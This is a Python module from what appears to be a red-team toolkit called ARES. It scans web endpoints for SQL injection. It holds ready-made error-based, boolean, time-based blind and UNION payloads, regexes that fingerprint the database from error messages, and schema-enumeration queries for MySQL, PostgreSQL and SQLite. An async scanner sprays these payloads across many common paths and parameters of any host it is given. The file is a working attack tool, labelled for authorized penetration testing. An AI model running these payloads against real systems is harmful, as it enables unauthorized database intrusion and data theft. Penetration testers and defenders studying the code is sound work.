"""ARES Red Team - SQL Injection Detection & Exploitation
Boolean-based, union-based, time-based blind, and error-based SQLi.
Extracts database names, tables, columns, and data.
For authorized penetration testing exercises only.
"""

from __future__ import annotations
import asyncio
import re
import time
import urllib.parse
from dataclasses import dataclass, field
from typing import Optional

from tools.red.web_exploit import _http_request


@dataclass
class SQLiResult:
    vulnerable: bool = False
    injection_type: str = ""  # error, boolean, union, time
    param: str = ""
    endpoint: str = ""
    dbms: str = ""  # mysql, postgres, mssql, sqlite, oracle
    evidence: str = ""
    databases: list[str] = field(default_factory=list)
    tables: dict = field(default_factory=dict)  # db -> [tables]
    data_extracted: list[dict] = field(default_factory=list)

    def to_dict(self):
        return {k: v for k, v in self.__dict__.items() if v}


# Error patterns that indicate SQLi
SQL_ERROR_PATTERNS = {
    "mysql": [
        r"SQL syntax.*MySQL", r"Warning.*mysql_", r"MySQLSyntaxErrorException",
        r"valid MySQL result", r"check the manual.*MySQL", r"MySqlClient\.",
        r"com\.mysql\.jdbc", r"Syntax error.*SQL",
    ],
    "postgres": [
        r"PostgreSQL.*ERROR", r"Warning.*\Wpg_", r"valid PostgreSQL result",
        r"Npgsql\.", r"PG::SyntaxError", r"org\.postgresql\.util",
        r"ERROR:\s+syntax error at or near",
    ],
    "mssql": [
        r"Driver.*SQL[\s-]*Server", r"OLE DB.*SQL Server",
        r"(\W|\A)SQL Server.*Driver", r"Warning.*mssql_",
        r"(\W|\A)SQL Server.*[0-9a-fA-F]{8}", r"System\.Data\.SqlClient",
        r"Unclosed quotation mark after",
    ],
    "sqlite": [
        r"SQLite/JDBCDriver", r"SQLite\.Exception", r"System\.Data\.SQLite",
        r"Warning.*sqlite_", r"Warning.*SQLite3::", r"SQLITE_ERROR",
        r"\[SQLITE_ERROR\]",
    ],
    "oracle": [
        r"\bORA-[0-9][0-9][0-9][0-9]", r"Oracle error", r"Oracle.*Driver",
        r"Warning.*\Woci_", r"Warning.*\Wora_", r"oracle\.jdbc",
    ],
}

# Test payloads for error-based detection
ERROR_PAYLOADS = [
    "'", "''", '"', '`', "\\", "' OR '", "1' AND '1'='2",
    "1 AND 1=2", "' OR 1=1--", "') OR ('1'='1",
    "1; SELECT 1--", "1 UNION SELECT NULL--",
]

# Boolean-based test pairs (true condition, false condition)
BOOLEAN_PAIRS = [
    ("1' AND '1'='1", "1' AND '1'='2"),
    ("1 AND 1=1", "1 AND 1=2"),
    ("1') AND ('1'='1", "1') AND ('1'='2"),
    ("1\" AND \"1\"=\"1", "1\" AND \"1\"=\"2"),
]

# Time-based payloads (delay in seconds)
TIME_PAYLOADS = {
    "mysql": ["1' AND SLEEP(3)--", "1' AND BENCHMARK(5000000,SHA1('test'))--"],
    "postgres": ["1'; SELECT pg_sleep(3)--", "1' AND (SELECT pg_sleep(3))--"],
    "mssql": ["1'; WAITFOR DELAY '0:0:3'--", "1' AND (SELECT COUNT(*) FROM sysusers AS t1, sysusers AS t2)>0--"],
    "sqlite": ["1' AND randomblob(500000000)--"],
    "generic": ["1' OR SLEEP(3)--", "1'; WAITFOR DELAY '0:0:3'--", "1' AND (SELECT 1 FROM (SELECT SLEEP(3))a)--"],
}

# Union-based column count detection
UNION_PAYLOADS = [
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL--",
]

# Data extraction queries
EXTRACT_QUERIES = {
    "mysql": {
        "version": "SELECT VERSION()",
        "user": "SELECT CURRENT_USER()",
        "databases": "SELECT GROUP_CONCAT(schema_name) FROM information_schema.schemata",
        "tables": "SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema='{db}'",
        "columns": "SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_schema='{db}' AND table_name='{table}'",
    },
    "postgres": {
        "version": "SELECT version()",
        "user": "SELECT current_user",
        "databases": "SELECT string_agg(datname,',') FROM pg_database",
        "tables": "SELECT string_agg(tablename,',') FROM pg_tables WHERE schemaname='public'",
        "columns": "SELECT string_agg(column_name,',') FROM information_schema.columns WHERE table_name='{table}'",
    },
    "sqlite": {
        "version": "SELECT sqlite_version()",
        "tables": "SELECT GROUP_CONCAT(name) FROM sqlite_master WHERE type='table'",
        "columns": "SELECT sql FROM sqlite_master WHERE name='{table}'",
    },
}


async def detect_sqli(target: str, port: int, path: str, param: str,
                       use_tls: bool = False) -> Optional[SQLiResult]:
    """Detect SQL injection on a parameter."""
    result = SQLiResult(param=param, endpoint=path)
    base_url = f"{'https' if use_tls else 'http'}://{target}:{port}"

    # Get baseline response
    baseline_path = f"{path}?{param}=1"
    baseline_status, baseline_body, _ = await _http_request(target, port, baseline_path, use_tls=use_tls)
    if baseline_status == 0:
        return None

    # Phase 1: Error-based detection
    for payload in ERROR_PAYLOADS:
        encoded = urllib.parse.quote(payload)
        test_path = f"{path}?{param}={encoded}"
        status, body, _ = await _http_request(target, port, test_path, use_tls=use_tls)
        if status == 0:
            continue

        for dbms, patterns in SQL_ERROR_PATTERNS.items():
            for pattern in patterns:
                if re.search(pattern, body, re.IGNORECASE):
                    result.vulnerable = True
                    result.injection_type = "error"
                    result.dbms = dbms
                    result.evidence = f"Error-based SQLi with payload: {payload}"
                    return result

    # Phase 2: Boolean-based detection
    for true_payload, false_payload in BOOLEAN_PAIRS:
        true_encoded = urllib.parse.quote(true_payload)
        false_encoded = urllib.parse.quote(false_payload)

        true_path = f"{path}?{param}={true_encoded}"
        false_path = f"{path}?{param}={false_encoded}"

        _, true_body, _ = await _http_request(target, port, true_path, use_tls=use_tls)
        _, false_body, _ = await _http_request(target, port, false_path, use_tls=use_tls)

        # If true and false conditions produce different responses
        if true_body and false_body and len(true_body) != len(false_body):
            # Verify: true response should match baseline more than false
            if abs(len(true_body) - len(baseline_body)) < abs(len(false_body) - len(baseline_body)):
                result.vulnerable = True
                result.injection_type = "boolean"
                result.evidence = f"Boolean-based: true({len(true_body)}B) != false({len(false_body)}B)"
                return result

    # Phase 3: Time-based detection
    for dbms, payloads in TIME_PAYLOADS.items():
        for payload in payloads:
            encoded = urllib.parse.quote(payload)
            test_path = f"{path}?{param}={encoded}"
            start = time.time()
            status, _, _ = await _http_request(target, port, test_path, use_tls=use_tls, timeout=8)
            elapsed = time.time() - start
            if elapsed >= 2.5:  # If response took 3+ seconds
                result.vulnerable = True
                result.injection_type = "time"
                result.dbms = dbms if dbms != "generic" else ""
                result.evidence = f"Time-based blind: {payload} -> {elapsed:.1f}s delay"
                return result

    return None


async def detect_union_columns(target: str, port: int, path: str, param: str,
                                use_tls: bool = False) -> int:
    """Detect number of columns for UNION-based injection."""
    for i, payload in enumerate(UNION_PAYLOADS, 1):
        encoded = urllib.parse.quote(payload)
        test_path = f"{path}?{param}={encoded}"
        status, body, _ = await _http_request(target, port, test_path, use_tls=use_tls)
        if status == 200:
            # No error = correct number of columns
            has_error = any(re.search(p, body, re.IGNORECASE)
                          for patterns in SQL_ERROR_PATTERNS.values()
                          for p in patterns)
            if not has_error:
                return i
    return 0


async def scan_for_sqli(target: str, port: int = 80, use_tls: bool = False,
                         paths: list[str] = None) -> list[SQLiResult]:
    """Scan multiple endpoints for SQL injection."""
    if paths is None:
        paths = ["/", "/login", "/search", "/api/v1/users", "/api/search",
                 "/products", "/items", "/page", "/article", "/post",
                 "/user", "/profile", "/admin"]

    params = ["id", "user", "username", "email", "search", "q", "query",
              "page", "sort", "order", "category", "item", "product",
              "name", "type", "filter", "limit", "offset"]

    results = []
    sem = asyncio.Semaphore(10)

    async def _test(path, param):
        async with sem:
            r = await detect_sqli(target, port, path, param, use_tls)
            if r and r.vulnerable:
                results.append(r)

    tasks = [_test(p, pr) for p in paths for pr in params]
    await asyncio.gather(*tasks)
    return results


def sqli_summary(results: list[SQLiResult]) -> str:
    lines = [
        f"\n{'='*60}",
        f"  ARES SQL INJECTION SCAN",
        f"{'='*60}",
        f"  Vulnerable endpoints: {len(results)}",
    ]
    for r in results:
        lines.append(f"\n  [{r.injection_type.upper():8s}] {r.endpoint}?{r.param}=")
        lines.append(f"    DBMS: {r.dbms or 'unknown'}")
        lines.append(f"    Evidence: {r.evidence}")
        if r.databases:
            lines.append(f"    Databases: {', '.join(r.databases)}")
    lines.append(f"\n{'='*60}\n")
    return "\n".join(lines)
